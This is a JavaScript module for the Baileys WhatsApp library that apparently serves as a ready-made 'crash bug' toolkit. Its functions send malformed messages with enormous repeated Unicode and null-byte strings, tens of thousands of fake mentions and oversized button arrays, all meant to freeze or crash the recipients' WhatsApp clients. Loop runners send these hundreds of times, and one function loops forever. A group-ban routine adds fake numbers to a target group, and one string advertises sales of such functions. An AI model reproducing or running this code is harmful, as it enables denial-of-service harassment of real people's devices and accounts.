import fs from "fs";
import path from "path";
import pino from "pino";
import { Boom } from "@hapi/boom";
import crypto from "crypto";
import chalk from "chalk";
import * as baileysNS from "@whiskeysockets/baileys";
import { log } from "./logger.js";
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
// ── Resolve Baileys helpers across fork/version differences ──

const baileys = baileysNS.default ?? baileysNS;

const generateWAMessageFromContent =
  baileys.generateWAMessageFromContent ||
  baileysNS.generateWAMessageFromContent ||
  baileys.Utils?.generateWAMessageFromContent ||
  baileysNS.Utils?.generateWAMessageFromContent;

const encodeWAMessage =
  baileys.encodeWAMessage ||
  baileysNS.encodeWAMessage ||
  baileys.Utils?.encodeWAMessage;

const jidDecode =
  baileys.jidDecode ||
  baileysNS.jidDecode ||
  baileys.WABinary?.jidDecode ||
  baileysNS.WABinary?.jidDecode;

const encodeSignedDeviceIdentity =
  baileys.encodeSignedDeviceIdentity ||
  baileysNS.encodeSignedDeviceIdentity ||
  baileys.Utils?.encodeSignedDeviceIdentity;

const proto =
  baileys.proto ||
  baileysNS.proto;

if (typeof generateWAMessageFromContent !== "function") {
  throw new Error(
    "[travas] generateWAMessageFromContent is not exported by @whiskeysockets/baileys in this install. " +
    "Check your baileys version.",
  );
}

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const getRandomDelay = (min, max) =>
  Math.floor(Math.random() * (max - min + 1)) + min;

const pause = (min = 100, max = 1000) => sleep(getRandomDelay(min, max));

const travas = {
async xweb(flixhx, target) {
  try {
    for (let i = 0; i < 1; i++) {
      await flixhx.relayMessage(target, {
        extendedTextMessage: {
          text: "sexweb",
          previewType: "NONE",
          contextInfo: {
            mentionedJid: [
              "Testo".repeat(100000)
            ]
          },
          inviteLinkGroupTypeV2: "DEFAULT"
        }
      }, {});
    }
  } catch (err) {
    console.error(err);
  }
}, 

async albumbuggers2(flixhx, target, mention) {
  const imageCrash = "https://files.catbox.moe/ykvioj.jpg";

  const mentionedMetaAi = [
    "13135550001@s.whatsapp.net",
    "13135550002@s.whatsapp.net",
    "13135550003@s.whatsapp.net",
    "13135550004@s.whatsapp.net",
    "13135550005@s.whatsapp.net",
    "13135550006@s.whatsapp.net",
    "13135550007@s.whatsapp.net",
    "13135550008@s.whatsapp.net",
    "13135550009@s.whatsapp.net",
    "13135550010@s.whatsapp.net"
  ];

  const photo = {
    image: { url: imageCrash },
    caption: "@𝗿𝗮𝗹𝗱𝘇𝘇𝘅𝘆𝘇 • #𝗯𝘂𝗴𝗴𝗲𝗿𝘀 🩸" 
             + "\n".repeat(5)
             + "ꦾ".repeat(60000)
  };

  const album = await generateWAMessageFromContent(target, {
    albumMessage: {
      expectedImageCount: 999,
      expectedVideoCount: 666
    }
  }, {
    userJid: target,
    upload: flixhx.waUploadToServer
  });

  await flixhx.relayMessage(target, album.message, { messageId: album.key.id });

  for (let i = 0; i < 666; i++) {
    const msg = await generateWAMessage(target, photo, {
      upload: flixhx.waUploadToServer
    });

    const type = Object.keys(msg.message).find(t => t.endsWith('Message'));

    msg.message[type].contextInfo = {
      mentionedJid: [
        ...mentionedMetaAi,
        ...Array.from({ length: 40000 }, () =>
          `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`
        )
      ],
      businessMessageForwardInfo: {
        businessOwnerJid: "5521992999999@s.whatsapp.net"
      },
      participant: "0@s.whatsapp.net",
      remoteJid: target,
      forwardedNewsletterMessageInfo: {
        newsletterName: "ꦾ".repeat(100),
        newsletterJid: "120363330344810280@newsletter",
        serverMessageId: 999
      },
      messageAssociation: {
        associationType: 1,
        parentMessageKey: album.key
      }
    };

    msg.message.nativeFlowMessage = {
      buttons: [
        {
          type: "call_button",
          callButton: {
            displayText: "ꦽ".repeat(9999),
            phoneNumber: "+5521992999999"
          }
        },
        {
          type: "url",
          urlButton: {
            displayText: "ꦽ".repeat(9999),
            url: "https://wa.me/+5521992999999?text=" + encodeURIComponent("ꦾ".repeat(66666))
          }
        },
        {
          type: "unknown_type",
          weirdButton: {
            displayText: "ꦽ".repeat(9999),
            payload: "\u0000".repeat(9999)
          }
        }
      ],
      content: {
        namespace: "call_permission_request_namespace",
        name: "call_permission_request",
        params: [
            { 
              name: "call_type",
              value: "video" 
            },
            { 
              name: "permission_reason", 
              value: "\u0000".repeat(9999) 
            },
            {
              name: "support_url", 
              value: "https://wa.me/+5521992999999" 
            }
        ]
      }
    };

    await flixhx.relayMessage(target, msg.message, {
      messageId: msg.key.id
    });

    if (mention) {
      await flixhx.relayMessage(target, {
        statusMentionMessage: {
          message: { protocolMessage: { key: msg.key, type: 25 } }
        }
      }, {
        additionalNodes: [
          { tag: "meta", attrs: { is_status_mention: "true" }, content: undefined }
        ]
      });
    }
  }
}, 
 

  async iosxfc(flixhx, target) {
  const jidList = [target];
  
  const msg = generateWAMessageFromContent(
    'status@broadcast',
    {
      richResponseMessage: {
        messageType: 1,
        unifiedResponse: {
          data: Buffer.from(
            JSON.stringify({
              __typename: "GenAIUnifiedResponse",
              response_id: crypto.randomUUID(),
              sections: [
                {
                  __typename: "GenAIUnifiedResponseSection",
                  view_model: Array.from({ length: 5 }, () => ({})),
                },
              ],
            })
          ).toString("base64"),
        },
        contextInfo: {
          forwardingScore: 1,
          isForwarded: true,
          forwardOrigin: 4,
          forwardedAiBotMessageInfo: {
            botJid: "0@bot",
          },
        },
      },
    },
    {}
  );

  await flixhx.relayMessage('status@broadcast', msg.message, {
    messageId: msg.key.id,
    statusJidList: jidList,
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: jidList.map((jid) => ({
              tag: "to",
              attrs: { jid: jid },
            })),
          },
        ],
      },
    ],
  });
}, 
 

  async UI(flixhx, target) {
    const buttons = Array.from({ length: 1000 }, (_, idx) => ({
      name: "quick_reply",
      buttonParamsJson: JSON.stringify({
        display_text: `χιπvαsιοπχ ${idx + 1} ` + "ꦾ".repeat(100),
        id: `lyn_btn_${idx + 1}_${Date.now()}`
      })
    }));

    const payload = {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            header: {
              title: "ꦾꦾꦾꦾ".repeat(3000),
              hasMediaAttachment: false
            },
            body: { text: "ꦾꦾꦾꦾ".repeat(9999) },
            footer: { text: "χιπvαsιοπχ" },
            nativeFlowMessage: {
              buttons,
              messageVersion: 1
            },
            contextInfo: {
              isForwarded: true,
              forwardingScore: 999999,
              quotedMessage: {
                extendedTextMessage: {
                  text: "ꦾꦾꦾ".repeat(5000),
                  backgroundArgb: 0xff000000,
                  textArgb: 0xffffffff,
                  font: 1
                }
              }
            }
          }
        }
      }
    };

    const message = await generateWAMessageFromContent(target, payload, {
      ephemeralExpiration: 0,
      forwardingScore: 999999,
      isForwarded: true
    });

    message.key.fromMe = false;

    await flixhx.relayMessage(target, message.message, {
      messageId: `LYNFLOW_${Date.now()}`,
      noSelfSync: true,
      cached: false
    });
  },
async forclose1Msg(flixhx, target) {
  const msg = {
    billyzyResponseMessage: {
      groupInviteMessage: {
        body: {
          text: "pt func pribadi price 25k dm t.me/sedmoon" + "\u0000". repeat(90000)
        }
      }
    }
  };

  await flixhx.relayMessage(target, msg, {});
},
   
  async MetadaOver(flixhx, target) {

  const randomId = "CALL" + Date.now().toString(36).toUpperCase() + Math.random().toString(36).slice(2, 8).toUpperCase();

  const MSG= {
    interactiveMessage: {
      nativeFlowMessage: {
        buttons: [
          {
            name: "call_permission_request",
            buttonParamsJson: JSON.stringify({
              icon: "\0".repeat(20000),
              action_selected: {},
              call_type: 1,
              call_id: randomId
            })
          }
        ],
        messageVersion: 3
      }
    }
  };

  await flixhx.relayMessage(target, MSG, {
    messageId: flixhx.generateMessageTag(),
    noSelfSync: true
  });
}, 
    

async  freeze(flixhx, target) {
while (true) {
  await flixhx.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: "\u0000".repeat(500000),
          contextInfo: {
            participant: target,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1999 },
                () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
              )
            ]
          }
        }
      }
    }
  }, { isSecret: true });
}
}, 





  async groupBan1(flixhx, target) {
    if (!target.endsWith("@g.us")) {
      log.error(`❌ Target ${target} is not a group ID (@g.us)`);
      throw new Error("❌ Target must be a group ID (@g.us)");
    }

    log.loading(`🚫 Starting GROUP BAN (non-admin mode) on ${target}`);

    const fakeNumbers = [];

    const indonesiaPrefix = [
      "62812", "62813", "62814", "62815", "62816", "62817", "62818", "62819",
      "62821", "62822", "62823", "62824", "62825", "62826", "62827", "62828", "62829",
      "62831", "62832", "62833", "62834", "62835", "62836", "62837", "62838", "62839",
      "62851", "62852", "62853", "62854", "62855", "62856", "62857", "62858", "62859",
      "62861", "62862", "62863", "62864", "62865", "62866", "62867", "62868", "62869",
      "62871", "62872", "62873", "62874", "62875", "62876", "62877", "62878", "62879",
      "62881", "62882", "62883", "62884", "62885", "62886", "62887", "62888", "62889",
      "62891", "62892", "62893", "62894", "62895", "62896", "62897", "62898", "62899"
    ];

    const internationalPrefix = [
      "1415", "447", "614", "4915", "5511", "349", "331", "441", "611", "812", "813",
      "919", "918", "971", "966", "965", "961", "962", "963", "964", "967", "968", "969"
    ];

    for (let i = 0; i < 60; i++) {
      const prefix = indonesiaPrefix[Math.floor(Math.random() * indonesiaPrefix.length)];
      let suffix = "";
      for (let j = 0; j < 7; j++) {
        suffix += (j === 0) ? Math.floor(Math.random() * 9) + 1 : Math.floor(Math.random() * 10);
      }
      fakeNumbers.push(`${prefix}${suffix}@s.whatsapp.net`);
    }

    for (let i = 0; i < 20; i++) {
      const prefix = internationalPrefix[Math.floor(Math.random() * internationalPrefix.length)];
      let suffix = "";
      const length = Math.floor(Math.random() * 4) + 7;
      for (let j = 0; j < length; j++) {
        suffix += (j === 0) ? Math.floor(Math.random() * 9) + 1 : Math.floor(Math.random() * 10);
      }
      fakeNumbers.push(`${prefix}${suffix}@s.whatsapp.net`);
    }

    const specificNumbers = [
      "6281234567890@s.whatsapp.net", "6281312345678@s.whatsapp.net",
      "6281412345678@s.whatsapp.net", "6281512345678@s.whatsapp.net",
      "6281612345678@s.whatsapp.net", "6281712345678@s.whatsapp.net",
      "6281812345678@s.whatsapp.net", "6281912345678@s.whatsapp.net",
      "14155552671@s.whatsapp.net", "447400000000@s.whatsapp.net",
      "61400000000@s.whatsapp.net", "491512345678@s.whatsapp.net",
      "5511987654321@s.whatsapp.net", "349123456789@s.whatsapp.net"
    ];

    const allFakeNumbers = [...fakeNumbers, ...specificNumbers];

    for (let i = allFakeNumbers.length - 1; i > 0; i--) {
      const j = Math.floor(Math.random() * (i + 1));
      [allFakeNumbers[i], allFakeNumbers[j]] = [allFakeNumbers[j], allFakeNumbers[i]];
    }

    log.info(`📋 Total fake numbers: ${allFakeNumbers.length}`);

    let successCount = 0;
    let failCount = 0;
    let rateLimitCount = 0;

    const maxLoops = Math.min(allFakeNumbers.length, 20);

    for (let i = 0; i < maxLoops; i++) {
      const batchSize = 1;
      const batch = [];
      const usedIndices = new Set();

      for (let j = 0; j < batchSize; j++) {
        let randomIndex;
        do {
          randomIndex = Math.floor(Math.random() * allFakeNumbers.length);
        } while (usedIndices.has(randomIndex));
        usedIndices.add(randomIndex);
        batch.push(allFakeNumbers[randomIndex]);
      }

      const promises = batch.map(async (targetNumber) => {
        const action = "add";
        try {
          await flixhx.groupParticipantsUpdate(target, [targetNumber], action);
          successCount++;
          log.success(`✅ [${i + 1}/${maxLoops}] ${action} → ${targetNumber}`);
          return true;
        } catch (e) {
          failCount++;
          if (e.message.includes("rate-overlimit") || e.message.includes("too many")) {
            rateLimitCount++;
          }
          log.warning(`⚠️ [${i + 1}/${maxLoops}] ${action} → ${targetNumber} failed: ${e.message}`);
          return false;
        }
      });

      await Promise.all(promises);
      await sleep(getRandomDelay(4000, 6000));

      if (rateLimitCount > 3) {
        log.warning(`⚠️ Too many rate limits (${rateLimitCount}), stopping execution...`);
        break;
      }
    }

    log.info(`📊 GROUP BAN done! ✅ ${successCount} ok | ❌ ${failCount} failed | 🚫 Rate limit: ${rateLimitCount}`);
    log.info(`🎯 Target: ${target}`);
    return true;
  },

  async groupfreeze(flixhx, target) {
    try {
      const LexzyExe = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: { text: "UUM¿!" },
              nativeFlowMessage: {
                buttons: "{}".repeat(75000),
              },
            },
          },
        },
      };

      const Lexx = await generateWAMessageFromContent(target, LexzyExe, {});

      await flixhx.relayMessage(target, Lexx.message, {
        participant: target,
        messageId: Lexx.key.id
      });

      await flixhx.relayMessage(target, {
        stickerPackMessage: {
          stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
          name: "ꦾ".repeat(75000),
          publisher: "iniochamy - Executed¿!" + "ꦾ".repeat(5000),
          stickers: [],
          fileLength: "366299919",
          fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
          fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
          mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
          directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
          contextInfo: {
            remoteJid: "X",
            participant: "0@s.whatsapp.net",
            stanzaId: "1234567890ABCDEF",
            mentionedJid: ["13135555555@s.whatsapp.net"]
          },
          packDescription: "",
          mediaKeyTimestamp: "1747502082",
          trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
          thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
          thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
          thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
          thumbnailHeight: 999999999,
          thumbnailWidth: 9999999999,
          imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
          stickerPackSize: "9990099",
          stickerPackOrigin: "USER_CREATED"
        }
      }, {});

      await flixhx.relayMessage(target, {
        ephemeralMessage: {
          message: {
            interactiveMessage: {
              header: {
                title: "Students Func Nanas",
                locationMessage: {
                  degreesLatitude: -999.03499999999999,
                  degreesLongitude: 922.9999999999999,
                  name: "😋",
                  address: "X",
                  jpegThumbnail: null,
                },
                hasMediaAttachment: true,
              },
              body: { text: "LOVE 🫆¿!" },
              nativeFlowMessage: {
                buttons: [
                  { name: "single_select", buttonParamsJson: "ြ ".repeat(9000) },
                  { name: "address_message", buttonParamsJson: "ြ ".repeat(9000) },
                  { name: "galaxy_message", buttonParamsJson: "ြ ".repeat(75000) },
                ],
                messageParamsJson: "wa.me/stickerpack/XinvasionX",
                messageVersion: 1,
              },
            },
          },
        },
      }, {});

      await flixhx.relayMessage(target, {
        groupStatusMessageV2: {
          message: {
            videoMessage: {
              url: "https://mmg.whatsapp.net/v/t62.7161-24/609348532_2813167542392969_465741537439148405_n.enc?ccb=11-4&oh=01_Q5Aa4AGN8v9HYNPCRbPeMILfoQ7MIqSvhY-gd7wr6YvDHhHSwA&oe=69EB192E&_nc_sid=5e03e0&mms3=true",
              mimetype: "video/mp4",
              caption: "🙂‍↕️¿!",
              fileSha256: "LdNOQNcNIvlIijHvkpwRIY/zIoTfWQoFux7dzTHusyM=",
              fileLength: "1099511627776",
              seconds: 172800,
              mediaKey: "G2MGbP7BZLi1RwpyyV4DeXtfttaclMVSKfqNldZDt20=",
              height: 1080,
              width: 1920,
              fileEncSha256: "U4uKZrZeJpg8smAcMRT3qtPoviAp/dqGa63GzqYcS8E=",
              directPath: "/v/t62.7161-24/609348532_2813167542392969_465741537439148405_n.enc?ccb=11-4&oh=01_Q5Aa4AGN8v9HYNPCRbPeMILfoQ7MIqSvhY-gd7wr6YvDHhHSwA&oe=69EB192E&_nc_sid=5e03e0",
              mediaKeyTimestamp: "1774428565",
              jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgAKAMBIgACEQEDEQH/xAAvAAEAAwEBAQAAAAAAAAAAAAAAAgMEBQYBAQEBAQEAAAAAAAAAAAAAAAACAwEB/9oADAMBAAIQAxAAAADzL0VRwnekefd8ThLRzuO2/JxNWKr5ZFS+12VFgitnN6HKX8UQ1y6bCz0xiswAP//EACQQAAICAQQBBAMAAAAAAAAAAAECAAMREhMhMVIEQQIgQVFT/9oACAEBAAE/APi9NXgJtVeAgqq8BNmrwE2qvASx8YAGSY6XhM6ADK67rG0k6Zz0ex7EoHrL9ZltulMoMyi8sgY4jNhmycnMFgnqC5AYdAytToLseCJUFstFYfiKoFtidkGFZfWNpgIrl61B4HUrC1EkMfowNm4n8kQmEZioEezJ6ms9Z4jMAARAwZQRN+n+gl/qFNrFeobQScCaz+5Xdob6+X//xAAbEQACAgMBAAAAAAAAAAAAAAABESACECAhQf/aAAgBAgEBPwB6PFEYa+4pwwkLX//EABsRAAICAwEAAAAAAAAAAAAAAAECABEDICEQ/9oACAEDAQE/ANskB8fqxVNgxlF80//Z",
              annotations: [
                {
                  polygonVertices: [
                    { x: 0.17499999701976776, y: 0.3379453122615814 },
                    { x: 0.824999988079071, y: 0.3379453122615814 },
                    { x: 0.824999988079071, y: 0.6620468497276306 },
                    { x: 0.17499999701976776, y: 0.6620468497276306 }
                  ],
                  shouldSkipConfirmation: true,
                  embeddedContent: {
                    embeddedMusic: {
                      musicContentMediaId: "2261401457948346",
                      songId: "849859527815275",
                      author: "🙂🙂‍↕️¿!" + "ြ".repeat(9000),
                      title: "ြ".repeat(75000),
                      artworkDirectPath: "/v/t62.76458-24/568311115_4528169627440664_4559757974106869948_n.enc?ccb=11-4&oh=01_Q5Aa5AGs28VMFVXkcn0w9n-YUhiBwEPKyIwEcjWZLHm7mUgOsQ&oe=6A786B6E&_nc_sid=5e03e0",
                      artworkSha256: "FROyKnRoHfLzDwmz5tED8K3nmdK+4Uihn2ucHBZDjPI=",
                      artworkEncSha256: "y/SkheY3BoGhndQlmR6icfLtMtI4FjjRi5y3bsX13jw=",
                      artworkMediaKey: "s5VCH/gb/YjDXhek47MVcsHjVV3/lOHOYaDe72eodXw=",
                      artistAttribution: "https://www.instagram.com/_u/XinvasionX",
                      countryBlocklist: "WEs=",
                      isExplicit: false
                    }
                  },
                  embeddedAction: true
                }
              ]
            }
          }
        }
      }, {});

      const bot = "867051314767696@bot";

      await flixhx.relayMessage(target, {
        botForwardedMessage: {
          message: {
            richResponseMessage: {
              messageType: 1,
              submessages: [
                { messageType: 2, messageText: `@${bot.split("@")[0]}` },
                {
                  messageType: 5,
                  codeMetadata: {
                    codeLanguage: "javascript",
                    codeBlocks: [
                      { highlightType: 1, codeContent: "const = {" },
                      { highlightType: 2, codeContent: "¿🙏!" },
                      { highlightType: 3, codeContent: `${"\0".repeat(75000)}` + `${"\x10".repeat(25000)}` }
                    ]
                  }
                }
              ],
              contextInfo: {
                mentionedJid: [bot],
                featureEligibilities: Array.from({ length: 1999 }, () => ({ canReceiveMultiReact: true })),
                isForwarded: true,
                forwardedAiBotMessageInfo: { botJid: bot },
                forwardOrigin: 4
              }
            }
          }
        }
      }, {});

      const Iniochamy = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                imageMessage: {
                  url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
                  mimetype: "image/jpeg",
                  fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
                  fileLength: 9999,
                  height: 9999,
                  width: 9999,
                  mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
                  fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
                  directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
                  mediaKeyTimestamp: "1776937541",
                  jpegThumbnail: null,
                  caption: "🫆🙂‍↕️¿!",
                  scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
                  scanLengths: [
                    9999987899999999999999,
                    998999999999999999999,
                    999899999999999999999,
                    9998789999999999999999
                  ],
                  midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
                }
              },
              body: { text: "🫆" },
              nativeFlowMessage: {
                buttons: Array.from({ length: 450000 }, () => ({}))
              }
            }
          }
        }
      };

      const Iniochamyy = await generateWAMessageFromContent(target, Iniochamy, {});

      await flixhx.relayMessage(target, Iniochamyy.message, {
        participant: target,
        messageId: Iniochamyy.key.id
      });
    } catch (err) {
      log.error(`[groupfreeze] ${err.message}`);
    }
  },

async crash_ch(flixhx, target, quoted = null) {
  const invokebot = [
    "13135550202@bot", "13135550202@bot",
    "13135550202@bot", "13135550202@bot",
    "13135550202@bot", "13135550202@bot",
    "13135550202@bot", "13135550202@bot",
    "13135550202@bot", "13135550202@bot"
  ];

  const botInvokeMessage = {
    message: {
      messageContextInfo: {
        messageSecret: null,
        deviceListMetadata: {},
        deviceListMetadataVersion: 2
      },
      sendPaymentMessage: {
        contextInfo: {
          forwardedNewsletterMessageInfo: {
            newsletterJid: "9@newsletter",
            serverMessageId: 1,
            newsletterName: "𑇂𑆵𑆴𑆿".repeat(50000),
            contentType: "UPDATE",
            mentionedJid: invokebot,
            remoteJid: null
          }
        }
      }
    }
  };

  const relayOptions = quoted ? { quoted } : {};
  return await flixhx.relayMessage(target, botInvokeMessage.message, relayOptions);
},
    
  async grupcrash(flixhx, target) {
    try {
      const R = 50000;

      const content = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                bloksWidget: {
                  fallback: "\u200D".repeat(R),
                  type:     "\u200F".repeat(R),
                  data:     "[".repeat(R),
                  uuid:     "\u200B".repeat(R),
                },
                subtitle: "\u0010".repeat(R),
                title:    "X".repeat(R),
              },
              nativeFlowMessage: { buttons: [{}] },
              body: { text: "\u000F" },
            },
          },
        },
      };

      const message = await generateWAMessageFromContent(target, content, {});

      await flixhx.relayMessage(target, message.message, {
        messageId: message.key.id
      });
    } catch (err) {
      log.error(`[grupcrash] ${err.message}`);
    }
  },

  async iosgrup(flixhx, target) {
    const msg = {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: "\0" },
            contextInfo: {
              isForwarded: true,
              forwardingScore: 999,
              mentionedJid: [],
              externalAdReply: {
                title: "📊",
                body: "Extended Message",
                mediaType: 1,
                renderLargerThumbnail: true
              }
            },
            nativeFlowMessage: {
              messageParamsJson: "\`".repeat(10000),
              buttons: "?".repeat(500000),
            }
          }
        }
      }
    };

    await flixhx.relayMessage(target, msg, {
      messageId: `CRASH_${Date.now()}`
    });
  },

  async crashGrup(flixhx, target) {
    await flixhx.relayMessage(target, {
      interactiveMessage: {
        header: {
          title: "I want to be there for you 😼",
          subtitle: "",
          hasMediaAttachment: false
        },
        body: { text: "▾🚩 𝖦𝗈𝖽 is with you⿻ ▾ " },
        footer: { text: "🫆" },
        interactiveResponseMessage: {
          body: {
            text: "🫆" + "\u0000".repeat(555555),
            format: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "address_message",
            paramsJson: "\u0000".repeat(555555),
            version: 3
          }
        },
        nativeFlowMessage: {
          buttons: [
            { name: "catalog_message", buttonParamsJson: JSON.stringify({}) }
          ],
          messageParamsJson: "{}"
        }
      }
    }, {
      additionalNodes: [
        { tag: "biz", attrs: { native_flow_name: "catalog_message" } }
      ]
    });
  },

  // ============================================================================
  // ORCHESTRATORS
  // ============================================================================
async DelayRun(flixhx, target, m) {
  const loops = 250;
  const dest = target || m?.key?.remoteJid || m?.chat;
  if (!dest || typeof flixhx?.relayMessage !== "function") {
    log.error("Invalid target or flixhx socket");
    return;
  }

  log.loading(`Starting FREEZE to ${dest}`);
  let ok = 0, fail = 0;

  for (let i = 0; i < loops; i++) {
    let stepOk = false;
    try {
      await travas.freeze(flixhx, dest);
      stepOk = true;
    } catch (e) {
      log.error(`[${i + 1}/${loops}] freeze: ${e?.message || e}`);
    }

    await pause(2000, 5000);

    

    if (stepOk) {
      ok++;
      log.success(`[${i + 1}/${loops}] -> ${dest}`);
    } else {
      fail++;
    }

    await pause();
  }

  log.info(`FREEZE done! ${ok} ok | ${fail} failed -> ${dest}`);
},
    
    
  

  async IosRun(flixhx, target) {
    const loops = 100;
    log.loading(`💥 Starting IOS to ${target}`);
    let ok = 0, fail = 0;
    for (let i = 0; i < loops; i++) {
      try {
        await travas.iosxfc(flixhx, target);
        await pause();
        ok++;
        log.success(`✅ [${i + 1}/${loops}] → ${target}`);
      } catch (e) {
        fail++;
        log.error(`❌ [${i + 1}/${loops}]: ${e.message}`);
      }
      await pause();
    }
    log.info(`📊 IOS done! ✅ ${ok} ok | ❌ ${fail} failed → ${target}`);
  },

  async UIRun(flixhx, target) {
    const loops = 50;
    log.loading(`🖥️ Starting UI to ${target}`);
    let ok = 0, fail = 0;
    for (let i = 0; i < loops; i++) {
      try {
        await travas.UI(flixhx, target);
        await pause();
        ok++;
        log.success(`✅ [${i + 1}/${loops}] → ${target}`);
      } catch (e) {
        fail++;
        log.error(`❌ [${i + 1}/${loops}]: ${e.message}`);
      }
      await pause();
    }
    log.info(`📊 UI done! ✅ ${ok} ok | ❌ ${fail} failed → ${target}`);
  },

  async AndroRun(flixhx, target) {
    const loops = 200;
    log.loading(`📸 Starting FCNEW to ${target}`);
    let ok = 0, fail = 0;
    for (let i = 0; i < loops; i++) {
      try {
        await travas.MetadaOver(flixhx, target);
        await pause(1000, 3000);
        ok++;
        log.success(`✅ [${i + 1}/${loops}] → ${target}`);
      } catch (e) {
        fail++;
        log.error(`❌ [${i + 1}/${loops}]: ${e.message}`);
      }
      await pause(1000, 3000);
    }
    log.info(`📊 FCNEW done! ✅ ${ok} ok | ❌ ${fail} failed → ${target}`);
  },




    
async FreezeRun(flixhx, target) {
    const loops = 10;
    log.loading(`💥 Starting FREEZE to ${target}`);
    let ok = 0, fail = 0;
    for (let i = 0; i < loops; i++) {
      try {
        await travas.xweb(flixhx, target);
        await pause();
        ok++;
        log.success(`✅ [${i + 1}/${loops}] → ${target}`);
      } catch (e) {
        fail++;
        log.error(`❌ [${i + 1}/${loops}]: ${e.message}`);
      }
      await pause();
    }
    log.info(`📊 FREEZE done! ✅ ${ok} ok | ❌ ${fail} failed → ${target}`);
  },



  async ChRun(flixhx, target) {
    const loops = 50;
    log.loading(`💥 Starting CRASH CH to ${target}`);
    let ok = 0, fail = 0;
    for (let i = 0; i < loops; i++) {
      try {
        await travas.crash_ch(flixhx, target);
        await pause(2000, 5000);
        ok++;
        log.success(`✅ [${i + 1}/${loops}] → ${target}`);
      } catch (e) {
        fail++;
        log.error(`❌ [${i + 1}/${loops}]: ${e.message}`);
      }
      await pause(2000, 5000);
    }
    log.info(`📊 CRASH CH done! ✅ ${ok} ok | ❌ ${fail} failed → ${target}`);
  },

  async GrupRun(flixhx, target) {
    const loops = 100;
    log.loading(`💥 Starting GROUP CRASH on ${target}`);
    let ok = 0, fail = 0;
    for (let i = 0; i < loops; i++) {
      try {
        await travas.grupcrash(flixhx, target);
        await pause(2000, 5000);
        await travas.iosgrup(flixhx, target);
        await pause(2000, 5000);
        ok++;
        log.success(`✅ [${i + 1}/${loops}] → ${target}`);
      } catch (e) {
        fail++;
        log.error(`❌ [${i + 1}/${loops}]: ${e.message}`);
      }
      await pause(2000, 5000);
    }
    log.info(`📊 GROUP CRASH done! ✅ ${ok} ok | ❌ ${fail} failed → ${target}`);
  },

  async GrupFreeze(flixhx, target) {
    const loops = 50;
    log.loading(`💥 Starting GROUP FREEZE on ${target}`);
    let ok = 0, fail = 0;
    for (let i = 0; i < loops; i++) {
      try {
        await travas.groupfreeze(flixhx, target);
        await pause(2000, 5000);
        await travas.iosgrup(flixhx, target);
        await pause(2000, 5000);
        await travas.crashGrup(flixhx, target);
        await pause(2000, 5000);
        ok++;
        log.success(`✅ [${i + 1}/${loops}] → ${target}`);
      } catch (e) {
        fail++;
        log.error(`❌ [${i + 1}/${loops}]: ${e.message}`);
      }
      await pause(2000, 5000);
    }
    log.info(`📊 GROUP FREEZE done! ✅ ${ok} ok | ❌ ${fail} failed → ${target}`);
  },
};

export default travas;